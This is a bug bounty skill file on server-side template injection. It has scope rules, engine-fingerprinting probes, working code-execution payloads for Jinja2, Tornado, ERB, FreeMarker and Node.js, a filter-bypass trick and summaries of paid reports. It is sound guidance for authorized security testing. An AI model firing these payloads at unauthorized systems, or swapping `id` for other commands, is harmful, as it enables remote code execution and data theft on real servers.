---
name: bugbounty-ssti
description: >
  Server-side template injection (SSTI) on authorized targets. Use for Jinja2, Twig, Freemarker, ERB and other template engines, and format string evaluation in Python or LLM apps.
---

# Bug bounty: template injection

## Scope rule

Test only targets the user is authorized to test. Read the program's rules first. If scope is unclear, ask
before sending traffic. Use the user's own test accounts, read the least data that proves impact, and do not
run denial-of-service or destructive tests.

## Rules for safe proof

- Most programs do not want you exploring after code execution. Stop at one harmless command (Bootcamp p.317).
- Good proofs: `id`, `whoami`, `hostname`, or a 5 second sleep (Bootcamp p.315-316). `/etc/passwd` is world-readable and widely accepted as a file-read proof (Bootcamp p.317); `/etc/hostname` exposes less `(general knowledge)`.
- The books suggest creating a named marker file with `touch` (Bootcamp p.299, p.317). That changes the target, so use it only when output, timing and callbacks all fail, and tell the program the path.
- No reverse shells (often against program rules, Bootcamp p.317), web shells, persistence or privilege escalation.

## Template injection (SSTI)

### What to look for

- Anywhere input is displayed back, including custom emails, profile pages and error pages. Candidates overlap with XSS (Bootcamp p.292).
- Output may surface later or elsewhere, such as in a generated email or file (Bootcamp p.293).
- The bug is input concatenated into the template source. Input passed as a template variable is safe (Bootcamp p.290).

### How to test

1. **Provoke an error** with mixed syntax: `{{1+abcxx}}${1+abcxx}<%1+abcxx%>[abcxx]`. The undefined name may raise an error that names the engine (Bootcamp p.292-294).
2. **Do arithmetic:** `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, looking for `49` (Bootcamp p.293). `#{7*7}` covers Slim (Playbook 2 p.215 gives the tag).
3. **Try without delimiters.** If input already sits inside an expression, plain `7*7` evaluates (Bootcamp p.293).
   If adding `<tag>` blanks the output, close the expression first: `name}}<tag>` printing the name and the tag confirms it (WSTG p.331).
4. **Identify the engine:**

| Probe | Result | Likely engine |
|---|---|---|
| `{{7*'7'}}` | `7777777` | Jinja2 or Tornado (Playbook 2 p.206-207) |
| `{{7*'7'}}` | `49` | Twig (Bootcamp p.294) |
| `<%= 7*7 %>` | `49` | ERB (Playbook 2 p.212-213) |
| `${7*7}` | `49` | FreeMarker, Thymeleaf, Smarty or Mako (Bootcamp p.293-294) |
| `{{this}}` | `[object Object]` | a Node.js engine (Tips image 13) |

- **Mako check:** `${"z".join("ab")}` returns `azb`. (WHA p.176)

### Proving impact

Arithmetic already proves template injection, and is often enough (Bootcamp p.294). If the program needs code execution, use one harmless command:

- **Jinja2:** `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` in Flask (Playbook 2 p.209). Otherwise walk from `[].__class__.__base__.__subclasses__()` to a useful class (Bootcamp p.296-298; Playbook 2 p.208-209). Class positions differ per install, so search by name rather than a fixed index.
- **Tornado:** `{% import os %}{{os.popen("id").read()}}` (Playbook 2 p.211).
- **ERB:** ``<%= `id` %>``. **Slim:** ``#{`id`}`` (Playbook 2 p.213, p.215).
- **FreeMarker:** `${"freemarker.template.utility.Execute"?new()("id")}` (Playbook 2 p.217).
- **Node.js:** `{{this.constructor.constructor('return process.pid')()}}` where the engine allows it (adapted from Tips image 13, which omits `return`).

What you can reach depends on the classes loaded, and code execution is not always possible (Playbook 2 p.209). tplmap automates detection and exploitation (Bootcamp p.299).

Note: Tips image 13 lists Smarty `{php}` tags. Smarty 3 deprecated them and later versions removed them.

### Paid report patterns

- **The page is safe, the email is not.** Put `{{1+1}}` in your name, then trigger every message that uses it: profile change, invitation, receipt. Uber's rider site showed it as text, but the email said `2`. $10,000, H1 125980. (Real-World pp.165-170)
- **One product feeds another.** The rider site did not use Jinja2; a sibling system did. Pick payloads for the whole company's stack, not only the page in front of you. (Real-World pp.166, 169-170)
- **An error in the email is a lead.** `{{7*7}}` in an invitation returned a Smarty stack trace. Then, step by step: `{$smarty.version}` proved evaluation, `{php}print "Hello"{/php}` proved code. $400, H1 164224. (Real-World pp.172-178)
- **Blank output may be a length limit.** A full file came back empty; reading 100 characters worked. Shorten the output before you give up. (Real-World pp.175-177)
- **Second-stage check for Jinja2:** `{% for c in [1,2,3]%}{{c,c,c}}{% endfor %}` shows real template logic without touching the system. Orange stopped there and was still paid in full. (Real-World pp.167-169)
- **Rails:** a parameter that names a view (`?template=dashboard`) may reach `render`. Old versions also searched the file system (CVE-2016-0752). `render inline:` with your input is ERB injection on any version. (Real-World pp.170-172)

### False positives

- **Client-side templates.** AngularJS also evaluates `{{1+1}}` in the browser (Playbook 2 p.229). Check the raw response: if it still contains the braces, this is client-side injection and belongs with XSS.

## Jinja2 when `.` or `__` is filtered

Store names in variables and use the `attr` filter, for example `{% set mro = "__mro__" %}` then `string|attr(class)|attr(mro)`. (WEB-300 p.295) Old `__subclasses__()[40]` file-read payloads are Python 2; index numbers differ on Python 3. (WEB-300 p.280)

## Newer research

### Template formats beyond Jinja2
- **When:** users choose a template format, or objects from JSON reach a formatter.
- **Test:** start with `{x.__class__}` or `{{x.__class__}}`. If it resolves, check whether you can pass a non-built-in object, since its methods lead to `__globals__`.
- **Why:** Python format strings and mustache allow attribute and index access without calls. The Jinja2 sandbox inspects only the template, so a permitted method that does something unsafe internally escapes it. Pydantic's deprecated `parse_raw` accepts pickle data.
- **Impact:** environment secrets, then code execution in LangSmith Playground. LangChain patched it in November and December 2025 (GHSA-6qv9-48xg-fc7f, GHSA-c67j-w6g6-q2cm). (CTBB: LangSmith template RCE) See `bugbounty-deserialization`.

## Research sources

- LangSmith template RCE: "Achieving remote code execution in LangSmith Playground using unsafe template formatting", Vladislav Nechakhin. https://lab.ctbb.show/research/langsmith-unsafe-formatting-to-rce

Products named are examples, not targets. Fix status is as each article gave it.

## Citations

- WEB-300 = OffSec Advanced Web Attacks and Exploitation (OSWE course book)

Page numbers are PDF pages. Lines marked `Note:` or `(general knowledge)` do not come from a source.
Payloads were not run against a live app, so verify them.

- Bootcamp = Bug Bounty Bootcamp (Vickie Li)
- Playbook 2 = Bug Bounty Playbook 2 (Ghostlulz)
- Tips (screenshots, by image number)
- WSTG = OWASP Web Security Testing Guide 4.2 (CC BY-SA)
- Real-World = Real-World Bug Hunting (Peter Yaworski), 458-page PDF
- WAHH2 = The Web Application Hacker's Handbook, 2nd edition (Stuttard, Pinto, 2011), 914-page PDF
- WHA = Web Hacking Arsenal (Rafay Baloch, CRC Press, 2025), 578-page PDF

## Related skills

`bugbounty-sql-injection`, `bugbounty-ssrf`, `bugbounty-rce`, `bugbounty-path-traversal`, `bugbounty-file-upload`, `bugbounty-xxe`, `bugbounty-deserialization`, `bugbounty-request-smuggling`, `bugbounty-http-headers`, `bugbounty-parser-waf`, `bugbounty-other-injection`
